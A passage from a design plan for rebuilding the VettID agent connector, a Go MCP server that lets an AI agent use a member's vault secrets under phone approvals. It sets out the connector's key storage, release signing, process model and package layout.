    hash with the path it ran from, and a run whose settings changed
    while it waited is decided again. A3.8 is split into A3.8a and A3.8b (§6). New texts in §11
    are marked NEW, for the owner's approval
  - 0.1.9: editorial (status as of 2026-10-26); no rule changes. §6
    status paragraph: nothing has merged in vettid-agent since
    2026-10-20 (#40) and the vault items and the Android work it waits
    for are still not built. §7.1: AV1, AV2, AV4, AV5 and AV6 carry a
    "Built" note with their vettid-vault pull requests
  - 0.1.8: editorial (status as of 2026-10-23): status notes for A0 to A6
    in §6 (A0 to A3 and A5 are built, vettid-agent #7 to #40). The
    header status stays "draft", see the note at the start of §6
  - 0.1.7: §7.2 and §7.4: ANDROID-PLAN 0.1.53 adds the "Devices &
    agents" section (AA1–AA5), approved by the owner (2026-10-20) with
    its recommendations as written, with its own decision table and
    the specification gaps it found (its decision 14). Following its
    decisions 2, 3 and 17: AA2 approves
    a pairing without initial grants (an agent's reading permissions
    are share rules, which `device.pair.approve{grants}` refuses), so
    A6 tests no LEASH grant of an owner type, only agent share rules;
    A6's "auto" step waits for AV9 on staging. The connector's code
    plan is unchanged.
  - 0.1.6: owner decisions of 2026-10-18 on signing. A5.2 and the macOS
    half of A5.3 resume; Windows Authenticode waits until the business
    entity exists. Release tags are signed (the owner's SSH key) and the
    release workflow refuses a tag GitHub cannot verify. A5.2 is one
    command on the owner's Mac (`scripts/sign-release`): check the tag,
    rebuild and compare, build, sign, notarize and staple
    `vettid-agent.app`, sign `SHA256SUMS` (an SSH signature, namespace
    `vettid-agent-release`, which carries its algorithm id), upload and
    publish after confirmation; no key ever reaches CI (AG4). The
    release key and the tag key are on the owner's YubiKey. The Apple
    account is the owner's individual Developer account. The public key
    is published on vettid.org when ready (owner OK, 2026-10-18).
    A5.2, A5.3, "What blocks what", §8 items 2–4.
  - 0.1.5: approved by the owner 2026-10-18, with every reveal asked
    on the phone and `each: false` never covering a shell or an
    interpreter. Owner decision of 2026-10-18: **four ways to use a secret**
    (AG13; VAULT-MESSAGING 0.42.0). Best first: use without seeing
    (today's `leash.execute_action`); run a command with the secret
    (`leash.run_with_secret`); a local proxy that adds an API key
    (`leash.open_proxy`, `leash.close_proxy`); reveal
    (`leash.request_secret`), now off for each item until the member
    turns it on, and sent once, as text only. §4.1, §4.7, new §4.9,
    A3.6–A3.9, AV9–AV11, AA7–AA8, risk 1, §11. The proxy's loopback
    listener is the one exception to AG1a's "no listener". §11 also
    collects, for approval in one pass, the connector texts that
    vettid-agent `main` and its PR #34 use and this plan did not draft.
    (AG10 stays withdrawn; the new decision takes the next free number.)
    Also the owner decisions of 2026-10-18 built in vettid-agent #36:
    a session the member ends in the app starts AG8's quiet period
    (`access_denied`); DPAPI notices for a domain account or a roaming
    profile (AG3, §4.2); the README note on revealed values (A3.6,
    done); `leash.request_secret` carries no `readOnlyHint` (§4.9).
  - 0.1.4: approved by the owner 2026-10-18. Owner decisions of
    2026-10-18. A1.5: macOS uses the data
    protection keychain only (option A), so only the signed app bundle
    (A5) can use it; a bare or unsigned build uses the passphrase
    protector (AG3, §4.2, A1.5, "What blocks what"). A5.2 and A5.3 are
    deferred. AG9 and §4.1: the code `superseded`, and what
    `leash.check_status` answers once a held request's approval window
    has passed. §4.4: only a `vault.status` that is not held ends a
    hold. A3.4: the hold test runs against the real clock, opt-in, with
    no dev clock in the vault. §4.5: agents never get the member's
    credential key, so a delegation's `iss` is checked for consistency
    only. Grant-set sequence numbers (VAULT-MESSAGING 0.41.0; §4.5,
    AV7, A3.5). The device's own access session in `vault.status`
    (VAULT-MESSAGING 0.41.0; §4.3, AV8); the connector's startup probe
    stays until the vault ships it. §4.6 and §8 item 1 no longer call
    the §7.3 questions open (answered in 0.1.2).
  - 0.1.3: owner decisions of 2026-10-17 during A1: the TPM protector
    keeps no key on the TPM, so `forget` cannot make an old copy of the
    state file recovered from the disk unopenable on the same computer
    (accepted; §4.2); a Windows passphrase file, or a regular file given
    by descriptor, must pass the same owner-only check as the state file.
  - 0.1.2: the owner's answers of 2026-10-17 to §7.3: Q1 recorded as a
    known difference in LEASH-IMPLEMENTATION; Q2 waits; Q3, Q4 and Q5
    in VAULT-MESSAGING 0.40.0 (a bound on access-session prompts, then
    AV6; re-pairing after a long absence; grants fetched when a session
    starts). AV6 is now planned vault work.
  - 0.1.1: owner decisions of 2026-10-17: AG0 agreed (agent first);
    AG1a decided as the simplest and most secure form: stdio only, one
    process started by the MCP client, no daemon, no local socket, no
    network listener and no service files; one pairing per MCP client;
    AG10 withdrawn; AG2–AG9, AG11 and AG12 accepted as recommended.
  - 0.1.0: first draft, for the owner's approval before any code is
    written. The plan for rebuilding the VettID agent connector in
    `vettid/vettid-agent` (Go) on the current architecture: a paired
    device of role `agent` (VAULT-MESSAGING §6.7), acting within access
    sessions and approvals (§6.8) under LEASH grants (§10.11). Starting
    point (what of the 2026-05 connector is worth keeping, and how the
    old code is retired); decisions with recommendations (§2); the
    package layout and its use of vettid-vault's reference client (§3);
    connector-specific matters: the agent-facing interface, keys at
    rest per platform, the process model, sessions and approvals, offline and
    locked vaults (§4); test vectors (§5); phases A0–A6 as small PRs
    with acceptance tests (§6); the work outside the repository in
    vettid-vault, vettid-android and vettid.org (§7); owner
    prerequisites (§8); coordination rules (§9); risks (§10); draft
    texts (§11). The agent-facing interface is an MCP server (owner
    decision of 2026-10-17, AG1); its transports are recommended in
    AG1a. Nothing in this plan changes a protocol
owner: Al Liebl (Mesmer)
related:
  - AGENT-SEPARATE-ACCOUNT.md (0.1.23) — the connector in its own account
    (AG14, A3.10, A5.5, A5.6; the macOS side is A5.4)
  - AGENT-LINUX-RUNTIME.md (0.1.6, draft) — the separate-account mode on
    Linux: units, the key as a systemd credential, the run helper (A5.6)
  - VAULT-MESSAGING.md (0.100.23) — §6.7, §6.8, §7, §8, §9.1, §10.2,
    §10.3, §10.11, §10.12; the connector's contract with the vault
  - LEASH-IMPLEMENTATION.md — "Connector"; the LEASH paper
    (`vettid/LEASH`), §3.3 MCP binding and §3.4
  - RELAY-PROTOCOL.md (0.9.4), RELAY-PLAN.md ("vettid-agent")
  - ARCHITECTURE.md (0.1.4), TECH-PREVIEW.md
  - STAGING-DEVELOPMENT-PLAN.md (0.1.2, §5 row 3)
  - ANDROID-PLAN.md (0.1.53) — "Devices & agents" (§4, approved), the
    `agents` History category, agent share-rule limits
  - PQC-MIGRATION.md (§4 row 5, release signing root)
  - IOS-PLAN.md (0.1.1) — the model for this plan's form
classification: public (no secrets; safe for github.com/vettid)
---

# Agent connector plan (v1)

The VettID agent connector, rebuilt in the existing `vettid/vettid-agent`
repository against the current vault: a small Go program that runs next
to an AI agent, pairs with the member's vault as a device of role
`agent`, and gives the agent a narrow, audited way to use what the
member has delegated to it. Nothing in this plan changes a protocol:
where the connector needs one, §7.3 says so and the change goes through
the owner as a vettid.org specification change.

**Who reads this.** The owner, to approve or change the decisions of §2;
then a Claude Code instance (the "implementing agent") that builds it.
Everything it needs is in this document, in the public repositories
(`vettid/vettid-agent`, `vettid/vettid-vault`, `vettid/vettid-relay`,
`vettid/vettid-android`, `vettid/vettid.org`, `vettid/LEASH`) and in the
specifications under `docs/` here. Paths below are relative to those
repositories. Commits read for this version: vettid.org `ccb7b20`,
vettid-vault `1ef2dd9` (2026-10-17), vettid-android `b54685f`
(2026-10-17), vettid-agent `11b5956` (2026-05-26), LEASH `85075df`
(2026-10-12); for 0.1.4, vettid-agent `0016eea` and its PR #34
(2026-10-18); for 0.1.5, vettid-agent `5cd72fe` (#36, 2026-10-18).

**Words.** The *agent* is the AI program (an MCP client such as an IDE
assistant or an agent framework). The *connector* is this program; in
the vault it is the device of role `agent`, and VAULT-MESSAGING calls it
"the agent" too. The *operator* is whoever installs and runs the
connector on a computer; usually the member.

## 1. Starting point

- **The existing connector** (`vettid-agent` `main`, last changed
  2026-05-26): about 11,900 lines of Go under `cmd/vettid-agent` and
  `internal/`. It implements the **old architecture**: NATS messaging
  to vettid.dev (`internal/nats`), the old enrollment by a 12-character
  invite code (`internal/registration`), its own X25519/ChaCha20
  constructions (`internal/crypto`), an encrypted `connection.enc`
  sealed with Argon2id over a passphrase and a *platform key* derived
  from machine attributes (`internal/credential`,
  `internal/fingerprint`), a local REST and WebSocket API
  (`internal/api`), and LEASH JWT helpers against vettid.dev's demo
  endpoints (`internal/leash`, `cmd/vettid-agent/leash.go`, `demo.go`).
  None of its protocol code talks to the current vault (LEASH-IMPLEMENTATION
  "Connector"; STAGING-DEVELOPMENT-PLAN §5 row 3). **Treat all of it as
  replaced.**
- **Worth keeping as ideas** (each rewritten against the current spec,
  with its tests):
  - *No secret caching*: item values pass through to the agent and are
    never written to disk or logs (old `CLAUDE.md` "Key Design
    Decisions"). Kept as a rule (§4.7).
  - *One connector, one vault*; several vaults or several agents on one
    computer are several state directories (`--state-dir`). Kept.
  - *A local rate limit in front of the vault* (old
    `internal/api/rate_limit.go`): a token bucket that fails fast before
    a request costs a vault round trip. Kept for the MCP tools (§4.1).
  - *Owner-only files on Windows* (draft PR #4, `internal/ownerfile`): a
    protected DACL with one entry for the current user, written beside
    the target and renamed over it, and checked on load. The design is
    reused in A1.1; the code is rewritten there.
  - *Passphrase strength rules* (old `internal/credential/passphrase.go`:
    at least 12 characters and 3 of 4 classes), for the passphrase
    protector only (§4.2).
  - The CI points of issue #3: actions pinned by commit SHA,
    `go-version-file: go.mod`, a gitleaks job, a Windows job, and
    `govulncheck` (old `Makefile` target `vuln`).
- **Dropped**: `internal/nats`, `internal/registration`,
  `internal/crypto` (the vault's own packages replace it, §3),
  `internal/credential` and its file format, `internal/fingerprint`
  (the machine-attribute platform key, §2 AG3), `internal/api` (REST and
  WebSocket; the interface is an MCP server, owner decision of
  2026-10-17, §2 AG1), `internal/leash` and the `leash`/`demo`
  subcommands (vettid.dev JWTs; the current format is VAULT-MESSAGING
  0.12.0's delegation and status statement), the `extend` and `rebind`
  subcommands, and the dependencies `nats.go`, `gorilla/websocket`,
  `zerolog`, `BurntSushi/toml` and `cobra` (the standard library's
  `flag` and `log/slog` suffice, as in vettid-vault's `vaultctl`).
- **Open issues and draft PRs on vettid-agent** (all opened 2026-10-13,
  Windows): #1 file-mode checks fail on Windows; #2 the machine
  fingerprint collects only the hostname on Windows; #3 a Windows CI job;
  #5 Smart App Control blocks unsigned test binaries; draft PRs #4
  (owner-only files via a DACL) and #6 (Windows machine attributes).
  Disposition, done in A0.1 by the implementing agent with a short
  comment pointing at this plan: **#1** closed by the rewrite (the new
  state store has Windows owner-only files from A1.1, with a test that
  runs on the Windows job); **#2** closed as not planned (the
  machine-attribute key is dropped, AG3); **#3** adopted in A0.1;
  **#5** kept open as the input to AG4 (Windows signing) and closed
  when signed builds run under Smart App Control (A5.3); **PR #4**
  closed, its design carried into A1.1; **PR #6** closed (AG3).
- **When the old code goes**: PR **A0.1** tags the old `main` as
  `legacy-v1-final`, pushes a branch `legacy/v1`, and removes the old
  code from `main` (as vettid-android did, ANDROID-PLAN D1, and as
  IOS-PLAN I0.1 does). The old GitHub releases are edited to say they
  are for the retired vettid.dev service. Nothing before A0.1 deletes
  anything.
- **The vault side is built.** Agent pairing with initial grants and a
  first access session (`vault/core.go` `hPairApprove`,
  `vault/handshakes.go`), access sessions and held approvals
  (`vault/access.go`: 60 s–24 h, 10-minute requests, 5-minute approvals,
  8 held per device), the agent role gate and the LEASH hook
  (`vault/inbound.go`), and LEASH itself (`features/leash/leash.go`:
  grants, delegations, status statements with rotation chains,
  cooldowns, the 20-referral cap, suspension after 30 refusals,
  summaries, `agent.request`) are in vettid-vault `main` and in staging
  images (staging's `enclave/releasecfg/staging.json` lists `leash`;
  production's `prod.json` lists no optional feature, so **no
  production vault answers agent pairing today**, VAULT-MESSAGING
  §11.10.8). `e2e/leash_test.go` and `e2e/leash_status_test.go` pair an
  agent through a real relay and exercise it with the reference client.
  A read of those files against §6.7, §6.8 and §10.11 for this plan
  found no difference in the enclave; the gaps are in the reference
  client and the dev stack (§7.1) and in what the spec leaves open
  (§7.3).
- **The reference client is the best evidence of what a connector
  does.** vettid-vault `client/` (package `client`, "the reference client
  for a vault's owner devices: an app, desktop or agent") pairs from a
  link, runs the handshake and shows the SAS, keeps the session through
  vault-initiated rekeys, refreshes tokens, follows identity rotation,
  and has the agent side of LEASH (`client/leash.go`: `AgentRequest`,
  `LeashGrants`, `LeashStatus`, `LeashPresent` with the quarter-lifetime
  refresh, `VerifyDelegation`). `cmd/vaultctl` drives it from the
  command line (`vaultctl pair -link`, `vaultctl agent request|grants|present`).
- **The Android app has no pairing or LEASH screens.** It parses agent
  QR kinds (`core/crypto/…/invite/Invite.kt`) and lists
  `device.session.pending` and `approval.pending` in Approvals, but can
  only decline them ("This version of the app does not pair desktops or
  agents, so it can only decline.", `feature/approvals` strings); the
  feed has `leash.*` texts and the History category `agents`
  (ANDROID-PLAN §4), and the share-rule model knows an agent subject
  (`core/data/…/items/Sharing.kt` `ShareSubject`). ANDROID-PLAN lists
  "Devices & agents" as later. Without the Android work of §7.2 no
  member can pair a connector with a staging vault; everything before
  that runs on the dev stack.

## 2. Decisions

All decided or accepted by the owner on 2026-10-17; recorded so that
the implementing agent does not reopen them.

| # | Decision | Recommendation | Alternatives | Needed by |
|---|---|---|---|---|
| AG0 | **Agent before desktop** | **Decided (owner, 2026-10-17): agent first.** It has no UI of its own, LEASH is the published differentiator, and the Android screens it needs (pairing, SAS, devices list, approvals) are the ones a desktop needs too, so the desktop then reuses them | — | — |
| AG1 | **Agent-facing interface** | **Decided (owner, 2026-10-17): an MCP server.** The local REST and WebSocket API of the old connector is dropped as the agent interface. This matches the LEASH paper's first binding (§3.3: "In the MCP binding it is an MCP server") and VAULT-MESSAGING §10.11's mapping (`leash.request_secret` → `agent.request{op: "item.get"}`, etc.); the tool set is in §4.1 | — | — |
| AG1a | **MCP transport and process model** | **Decided (owner, 2026-10-17): stdio only, one process.** The MCP client starts `vettid-agent mcp` itself and talks to it over its standard input and output; the process holds the state file's lock, talks to the vault directly, and exits when the client closes it. No daemon, no local socket or named pipe, no network listener, no service files: nothing on the computer but the client that started it can reach the tools. **One pairing per MCP client**: each client gets its own state directory (`--state-dir`), so the phone lists each separately with its own grants and can remove one without the others; a second process on the same state exits with "in use by another agent app". The connector reaches the vault only while a client runs it; it catches up on start (§4.6). (2026-10-18) One exception, with AG13: the loopback proxy of §4.9, only while an approved proxy lasts. **(0.1.16) The exception for the separate-account mode (AG14; AGENT-SEPARATE-ACCOUNT §4, §5):** the stub (`vettid-agent mcp --name <n>`), the connector service and their local channel (a named pipe on Windows, a Unix socket on Linux and macOS, reachable only by the member's account and the service; (0.1.16, the lead's call) an elevated administrator or root is also admitted, only for `pair`, `forget` and `status`, never for tools), and the vault reached while no client runs: the service is started on demand (Q5 b); after the last stub leaves it still reaches the vault while a run is in flight or a run's answer is kept (§4.9), and stops after its idle time. What is said above holds for the same-account connector, which stays for `use`, the catalog and reveal (Q2 a) | Rejected: a shared daemon behind an owner-only socket (more to build, install and protect; every process of the operator's user can reach the socket); Streamable HTTP on `127.0.0.1` (a listener, DNS rebinding exposure, a token file to protect); a plain CLI for agents to shell out to (needs shell access, no tool schema) | — |
| AG2 | **Language and reuse** | **Accepted (owner, 2026-10-17).** **Go, importing vettid-vault's packages**: `github.com/vettid/vettid-vault/client` for pairing, the session, tokens and LEASH, and `vms/leashwire` for verification, pinned to a vettid-vault commit. Established for this plan (§3.2): the module is public, AGPL-3.0 like vettid-agent, the packages are outside `internal/` (their own `internal/` imports are allowed transitively), the import graph has no AWS SDK, and a stripped binary importing `client` builds to about 5 MB. What the client lacks for a long-running connector is added **in vettid-vault's `client` package** by small PRs (§7.1 AV1–AV5), not forked | (a) Import only the `vms/*` wire packages and write the session runtime in vettid-agent (about 1,000 lines of protocol code that would drift from the reference); (b) reimplement everything from the spec and the §16 vectors (largest; a second protocol implementation to keep equal); (c) Rust (no shared code with the vault) | A0.2 |
| AG3 | **Keys and pairing state at rest** (a security path, §9 rule 6) | **Accepted (owner, 2026-10-17).** The device's secrets (its `ik`, `kem` and relay-key seeds, the vault record and session keyring: the client's `Save()` output) in **one state file**, XChaCha20-Poly1305 under a random 256-bit data key, the data key wrapped by a **platform protector**: **Linux**: TPM 2.0 (`/dev/tpmrm0`, a sealed object bound to the TPM) when present, else the passphrase protector; **macOS**: an item in the data protection keychain, `kSecAttrAccessibleWhenUnlockedThisDeviceOnly`, not synchronizable, usable only by the signed app bundle (owner decision of 2026-10-18, option A; §4.2); a bare or unsigned build uses the passphrase protector; **Windows**: DPAPI (user scope) plus the owner-only DACL of A1.1 (2026-10-18: a domain account or a roaming profile gets a notice, not a refusal, §4.2); **headless or containers**: the passphrase protector (Argon2id), from a prompt, a file descriptor or a credential file, with a warning that it is not machine-bound. The **machine-attribute platform key is dropped** (§4.2). **(0.1.16) In the separate-account mode (AG14)** the keys are under the connector's account, per platform: Windows, DPAPI of the virtual service account; Linux, `LoadCredentialEncrypted=` sealed to the TPM 2.0, never a passphrase typed at start, the data key generated by the elevated `pair` and sealed as the systemd credential (a key-handling change, §9 rule 6, with its own independent review before code; without a TPM 2.0, owner c on GC #15786: only with `--no-tpm` named at install, then systemd's host key (root-readable, not hardware-bound), said in `install`'s output and in `status`); macOS, the System keychain with an access list naming the connector's code-signing requirement (A5.4), subject to A5.4's keychain check; AGENT-SEPARATE-ACCOUNT §3 "Keys at rest", §4.2 here | (a) Keep the fingerprint key (hostname, machine id, CPU, disk serial, MAC; 3 of 5): readable by any local process, partly visible on the network, breaks on hardware changes, and failed on Windows (#2); (b) OS secret services only (GNOME Keyring/KWallet): absent on servers; (c) plain 0600 file (what `vaultctl` does; fine for tests only) | A1 |
| AG4 | **Platforms, distribution and signing** | **Accepted (owner, 2026-10-17).** **Linux amd64/arm64 first, then macOS arm64 and Windows amd64** (A5). Static, `CGO_ENABLED=0` builds where possible (macOS needs cgo for the Keychain and is built on a macOS runner or the owner's Mac), **reproducible** (`-trimpath`, fixed toolchain from `go.mod`, `SOURCE_DATE_EPOCH`, build ids stripped), with a script that rebuilds a release and compares hashes. **The owner signs**: a release signing key held offline by the owner signs `SHA256SUMS` (Ed25519 now; PQC-MIGRATION §4 row 5 names SLH-DSA-128s for this root in phase 2, so the signature format carries an algorithm id); macOS binaries with the owner's Apple Developer ID and notarized, as the app bundle `vettid-agent.app` (its Keychain entitlement needs the bundle, §4.2); Windows binaries with an Authenticode certificate whose key is on a hardware token the owner holds. **No third party holds a VettID signing key**: no cloud signing service that keeps the key (for example a CA-hosted or cloud-HSM signing service), no keyless signing that rests on a third party's identity. No auto-update in v1. **(0.1.16) The separate-account mode (AG14) is built in this order:** Windows (A3.10a to A3.10c, A5.5), then Linux (A5.6); macOS runs and proxies wait for A5.4 and signed builds (Q4 c) | Linux only for v1 (most agents run on Linux or macOS; Windows users wait); unsigned Windows builds (Smart App Control may block them outright, #5); Sigstore keyless (trust in a third party's CA and log) | A5 |
| AG5 | **v1 scope** | **Accepted (owner, 2026-10-17).** **Pairing** (pasted code, SAS, approval or rejection, unlink); **access sessions** (request, granted, ended, expiry); **grants** (list, updates, suspension, status statements kept fresh); **items through LEASH**: `catalog`, `item.get`, `item.use` (`hmac-sha256`), with referred requests and `leash.check_status`; **connection info**. **v1.1**: the delegable owner types as MCP tools (`connection.list`, `.get`, `message.send`, `.list`, `.get`, `.read`, `profile.get`, `action.list`, `.invoke`; §10.11 scope table). **Later**: presenting delegations to other tool servers with a proof of possession (waits for the LEASH MCP profile, §7.3 Q2), the vault's HTTP action (needs enclave egress, §10.11, §15 item 7), binary attestation (Q1) | All delegable types in v1 (messaging on the member's behalf is the most sensitive delegation and deserves its own review of texts and defaults) | A3 |
| AG6 | **Vault changes** | **Accepted (owner, 2026-10-17).** **Small enclave changes for v1**: the bound on access-session prompts (AV6, VAULT-MESSAGING 0.40.0, §7.3 Q3); (2026-10-18) grant-set sequence numbers (AV7, VAULT-MESSAGING 0.41.0) and the device's own session in `vault.status` (AV8); in a staging release. Otherwise small changes in vettid-vault's **reference client** (`client/`) and **dev stack** docs (§7.1), which need no vault release | Forking the client into vettid-agent | A2 |
| AG7 | **Testing** | **Accepted (owner, 2026-10-17).** Three layers: **unit** tests with fakes (MCP, the session runtime, state store, protectors, no network); **dev-stack integration** tests behind a build tag, against vettid-vault's `cmd/devstack` with `vaultctl` playing the member's app (§4.8); **staging** tests with **staging test accounts only**, the Android staging app on a test phone, and a written checklist (A6). Never real member data, never a production vault | Integration tests only through the vault's in-process e2e helpers (they are under `internal/`, not importable); staging only (slow, needs the Android work first) | A2 |
| AG8 | **When the connector asks for an access session** | **Accepted (owner, 2026-10-17).** **On the first tool call that needs one**, the connector sends `device.session.request{seconds}` (the operator's configured default, 1 h if unset) and answers the tool "Access requested on your phone". At most one request outstanding; after a denial or a request that expired unanswered, no new automatic request for 10 minutes; (owner decision, 2026-10-18) likewise after a session the member ended in the app (`device.session.ended{reason: "ended"}`), which also clears an outstanding request, while a session that simply expires starts no quiet period; during a quiet period after an ended session a tool call is answered `access_denied` with the text of §11 ("Access ended"); at most 6 automatic requests an hour. The vault answers a request within 10 minutes of the last accepted one `too_soon` (VAULT-MESSAGING 0.40.0, AV6); the connector keeps its own bound as well and waits for `allowed_after` | Only on the operator's explicit command (safer for the member's attention, but an agent then fails until a human runs a command) | A2.3 |
| AG9 | **Long approvals and MCP timeouts** | **Accepted (owner, 2026-10-17).** A tool call waits up to 20 s for its response. A request the vault holds (`approval.waiting`, up to 5 minutes) or that is still in flight returns `{status: "pending", request_id}`, or (0.1.24) `vault_unreachable` with its `request_id`, still in flight, when the vault has sent nothing at all since the tool call began (§4.4 "Locked vault"); `leash.check_status{request_id}` returns `pending`, the result, `denied`, `approval_timeout`, `expired`, `superseded` or (0.1.24) `vault_unreachable`, with the `request_id` while the request is still in flight. (Owner decision, 2026-10-18.) Once a held request's approval window (`exp`) has passed, `leash.check_status` still answers `pending`, with `waiting_for_approval` false and the text "Approval window passed" of §11; the vault's own answer is still collected and returned, normally `approval_timeout`. A request ends with `superseded` when the vault connection reports that another copy under the same request id took its place; it is not sent again. The process keeps waiting for the response in the background while it runs and keeps results for 10 minutes (memory only; a secret's value is dropped once returned) | Blocking the tool call for up to 5 minutes (many MCP clients time out tool calls well before that) | A3.2 |
| AG10 | **Daemon lifetime and service files** | **Withdrawn (owner, 2026-10-17)** with AG1a: there is no daemon and no service file. **(0.1.16) Stays withdrawn.** The separate-account mode is a different decision, AG14, which has a service per pairing; it does not reopen AG10 | — | — |
| AG14 | **The separate-account mode** | **Decided (owner, 2026-11-05, option c; build directed 2026-11-21, GC #15754).** The connector runs in an account of its own, as **a service per pairing** (`NT SERVICE\vettid-agent-<n>` on Windows, a system user on Linux, a hidden user on macOS), with **two runner accounts** (one per run slot) that run a run's program and can read none of the connector's state, profile or process, and **a stub in the agent's account** (`vettid-agent mcp --name <n>`: no keys, no state, no values) that passes MCP messages over a checked local channel. **Runs and proxies ship only in this mode** (`leash.run_with_secret` and `leash.open_proxy` answer `separate_account_required` otherwise; macOS: after signed builds, Q4 c, A5.4). **The same-account connector stays for `use`, the catalog and reveal** (Q2 a). The owner's answers of 2026-11-05 (AGENT-SEPARATE-ACCOUNT §9): 1 a folders per item through an administrator-only `share`; 2 a; 3 a three accounts and a service per pairing; 4 c; 5 b on demand; 6 a two slots, one reused only once every process of the last run is gone; 7 a `pair`, `forget` and `share` need an administrator; 8 a hardened profiles and pinned control files; 9 a files handed in and out. The vault cannot tell which mode a pairing runs in (AG11 is self-asserted), so "only in this mode" is the connector's own policy (note §2). Built by A3.10a to A3.10c and A5.5 (Windows), then A5.6 (Linux); A3.8b and A3.9 start after A5.5, and A5.6 gates Linux runs only (§6). (0.1.17) Q1, Q8 and Q9 are now carded: `folders` and `cwd_not_allowed`, and Q9's `inputs` and `output`, are in VAULT-MESSAGING 0.93.0 (card #15810; not built); the vault card is #15811 (AV12), the apps' #15812 (Android, AA9) and #15813 (iOS), `share` on Windows #15814 (A5.5a), hardened profiles and pinned control files (Q8) #15815 (A3.10e), files handed in and out #15816 (A3.10d), and the macOS runtime pieces (the run helper's macOS variant, a launchd job per run, killing every process of the runner uid, `getpeereid`, the Unix socket end, and a `--run-path` check that also reads macOS ACLs (`chmod +a`), not only the mode bits) #15817. `share` on Linux is not carded. Until these ship, runs use `work/` only. This is a separate decision from AG10, which stays withdrawn | Rejected (note §9): one service and runner per member user (the pairings would share them); the service only, no same-account connector; always running; one runner per run or per pairing; no elevation for `pair`, `forget` and `share` | A3.10 |
| AG11 | **What the connector reports about itself** | **Accepted (owner, 2026-10-17).** Its self-asserted name only (the operator chooses it; default "Agent on <host name>", editable before pairing). No machine attributes and no binary hash are sent: the vault does not accept them (§10.11 "out of the vault's scope") | Sending a binary hash in the `hs.init` profile (the vault would ignore or refuse unknown members) | A2.1 |
| AG12 | **Unlinked or refused** | **Accepted (owner, 2026-10-17).** On `device.unlinked`, the connector stops, deletes its state file (and the protector's key), and says so. On `token_revoked` for its own vault's mailbox without `device.unlinked`, it stops and tells the operator, and deletes only on the operator's `vettid-agent forget` (as an app offers an erase rather than erasing, §6.7.1, §8.6). A behavior-changing fix here takes the independent review of §9 rule 6. (0.1.16) In the separate-account mode the service cannot delete its own sealed credential or keychain item: see §4.2 "Wipe in the separate-account mode" | Erase on any refusal (a relay mistake would destroy a working pairing) | A2.2 |
| AG13 | **Four ways to use a secret** | **Decided (owner, 2026-10-18): all four, best first**; the agent uses the best way an item allows for its task (§4.9; VAULT-MESSAGING 0.42.0 §10.11 "Ways to use a secret"). **1. Use without seeing**: the vault does the action and returns only the result (`leash.execute_action`, `item.use`). **2. Run a command with the secret** (`leash.run_with_secret`): the phone approval shows the exact argv, the working directory and how the secret is passed; the connector starts that one process with the secret only in its environment, its standard input or an owner-only temporary file, with a minimal environment, and returns the exit code and output with the value redacted. **3. Local proxy for API keys** (`leash.open_proxy`): a loopback HTTP proxy, reached as a base URL, adds the key to requests for the item's bound host only, over verified TLS, for a bounded time per approval; the agent never sees the key. **4. Reveal** (`leash.request_secret`): only for items the member marked "may be shown to agents" (off by default, existing items included), sent once as text. Per agent and item, the member allows a **set** of ways (`use` always; `run`, `proxy` and `reveal` each on its own), not an order: run and proxy fit different secrets, and allowing a proxy for an API key must not let any command receive it | Ordered modes (each allows the ones below: simpler to show, but "proxy" would then allow "run" or the reverse); keep reveal as the only way (the value stays in the agent app's history); a proxy that terminates TLS with a local CA (§4.9) | A3.6 |

## 3. Architecture

### 3.1 Package layout

One Go module, `github.com/vettid/vettid-agent`, Go at vettid-vault's
`go.mod` version or later, one binary `vettid-agent`.

| Package | Contents |
|---|---|
| `cmd/vettid-agent` | Subcommands: `pair`, `mcp`, `status`, `forget`, `version`; flags only, no logic |
| `internal/state` | The state file (§4.2): format, atomic write, owner-only files (POSIX modes; Windows DACL), an exclusive lock per state directory, wipe |
| `internal/protect` | Protectors behind one interface: `passphrase`, `tpm` (Linux), `keychain` (macOS, cgo), `dpapi` (Windows); build tags per OS |
| `internal/vaultconn` | The connector's use of `client.Device`: one goroutine that owns it, collects and dispatches (until AV2 exists in the client), persists before acking (AV1), token and rekey maintenance, `device.unlinked`, `token_revoked` |
| `internal/access` | Access sessions (§6.8): request policy (AG8), granted, ended, expiry, `session_required`, `owner_check_required` |
| `internal/leash` | Grants, suspension, status statements (cache and refresh), `agent.request` with referred requests, pending results (AG9) |
| `internal/mcp` | The MCP server: tool definitions and handlers, the local rate limit, the stdio transport |
| `internal/pairing` | Code parsing (bare payload, `https://…/connect#…`, `vettid://connect#…`, inside surrounding text, §6.4; (0.1.22) the 8-character code, its salts, tags, redeem and blob, VAULT-MESSAGING §6.7.2), the pairing flow and its texts |
| `internal/devstack` (test only, build tag `devstack`) | Starting or finding a dev stack, driving `vaultctl` as the member's app, the dev relay mapping (§4.8) |
| `testdata/vectors/` | Copies of the vault's vectors used here, with `SOURCE.md` (§5), and the connector's own (`statefile.json`) |

Rules: only `internal/vaultconn` touches `client.Device`; only
`internal/state` and `internal/protect` touch keys at rest; `internal/mcp`
sees results, never keys. Logs (`log/slog`) carry ids, types, sizes and
error codes, never bodies, item values, codes or SAS.

### 3.2 Reusing vettid-vault's client (AG2)

Established on vettid-vault `1ef2dd9`:

- Module `github.com/vettid/vettid-vault`, public, AGPL-3.0 (vettid-agent
  is AGPL-3.0 too). No tags: depend on a pseudo-version of a `main`
  commit, recorded in `docs/SOURCE.md`, updated by its own PR.
- `client` and `vms/*` are not under `internal/`. They import
  `internal/strictjson`, `internal/cbor` and `internal/der`, which Go
  allows because the importing package is inside the vault module; a
  test build of an external module importing `client` and
  `vms/leashwire` compiles.
- Non-standard dependencies compiled in: `vettid-relay`'s `relayclient`
  and `relayauth`, `coder/websocket`, `golang.org/x/crypto` and
  `x/text`, and **btcsuite/btcd and decred secp256k1**, which come only
  from `client/wallet.go` (AV4 would remove them). No AWS SDK
  (the parent's dependencies stay out). About 5 MB stripped.
- Exported signatures return `strictjson.Object`, an internal type:
  usable through type inference (`o, err := d.Op(...)`), not nameable.
  The connector uses `Request`/`Send` with its own JSON types where it
  must name them.
- Limits for a long-running process: every waiting call (`Request`, `Op`, `WaitEvent`,
  `LeashPresent`) collects from the relay itself; `Poll` acknowledges
  each message right after handling it, before the caller can save the
  state; `approval.waiting` does not extend a wait; no application
  retries (§8.6); `device.unlinked` is an ordinary event. §7.1 lists
  the client changes; until they land, `internal/vaultconn` owns the
  device in one goroutine and uses only `Send`, `SendWithID`, `Poll`,
  `Events` and `Save`.

### 3.3 Runtime

```
MCP client ──stdio──> vettid-agent mcp ──relay (HTTPS)──> vault mailbox
                        │ started and stopped by the MCP client
                        │ owns the state file (locked) and client.Device (one goroutine)
```

